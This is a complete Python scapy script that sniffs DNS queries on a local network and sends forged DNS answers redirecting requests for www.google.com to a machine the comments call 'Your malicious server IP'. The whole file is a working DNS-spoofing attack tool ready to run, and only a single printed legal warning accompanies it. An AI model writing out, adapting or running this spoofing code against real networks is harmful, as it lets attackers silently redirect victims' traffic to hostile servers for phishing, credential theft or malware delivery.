from scapy.all import *
import sys

# Configuration
VICTIM_IP = "192.168.1.15"  # Example IP
TARGET_DOMAIN = "www.google.com"
FAKE_IP = "192.168.1.20"    # Your malicious server IP

def dns_spoof(packet):
    # Check if the packet is a DNS Query
    if packet.haslayer(DNSQR):
        qname = packet[DNSQR].qname.decode()
        
        # If the target domain is found in the query
        if TARGET_DOMAIN in qname:
            print(f"[+] Spoofing target: {qname}")
            
            # Craft a fake DNS Response
            spoofed_pkt = IP(dst=packet[IP].src, src=packet[IP].dst) / \
                          UDP(dport=packet[UDP].sport, sport=packet[UDP].dport) / \
                          DNS(id=packet[DNS].id, qr=1, aa=1, qd=packet[DNS].qd,
                              an=DNSRR(rrname=qname, rdata=FAKE_IP))
            
            # Send the fake packet
            send(spoofed_pkt, verbose=0)
            print(f" -> Sent fake IP: {FAKE_IP} to {packet[IP].src}")

print(f"[*] Starting DNS Spoofing on {TARGET_DOMAIN}...")
print("[!] LEGAL WARNING: Usage of this script for attacking targets without prior mutual consent is illegal.")
# Sniff for UDP packets on Port 53 (DNS)
sniff(filter="udp port 53", prn=dns_spoof, store=0)